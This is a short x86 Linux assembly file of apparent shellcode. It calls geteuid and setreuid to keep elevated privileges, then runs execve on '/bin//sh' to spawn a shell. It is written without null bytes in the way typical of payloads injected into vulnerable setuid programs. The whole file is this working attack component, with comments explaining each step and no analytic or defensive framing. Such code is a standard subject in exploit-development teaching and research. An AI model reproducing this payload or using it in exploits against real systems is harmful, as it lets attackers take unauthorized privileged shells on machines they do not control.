global _start
section .text
_start:
    xor eax, eax    ; clear eax
    mov al, 0x31    ; syscall: geteuid
    int 0x80
    mov ebx, eax    ; ebx = geteuid()
    mov ecx, eax    ; ecx = geteuid()
    xor eax, eax
    mov al, 0x46    ; syscall: setreuid(ebx, ecx)
    int 0x80
    xor eax, eax
    push eax        ; NULL terminator for string
    push 0x68732f2f ; '//sh'
    push 0x6e69622f ; '/bin'
    mov ebx, esp    ; ebx = pointer to '/bin//sh'
    push eax        ; NULL terminator for argv
    push ebx        ; push pointer to '/bin//sh'
    mov ecx, esp    ; ecx = argv = ["/bin//sh", NULL]
    mov edx, eax    ; edx = envp = NULL
    mov al, 0x0b    ; syscall: execve
    int 0x80

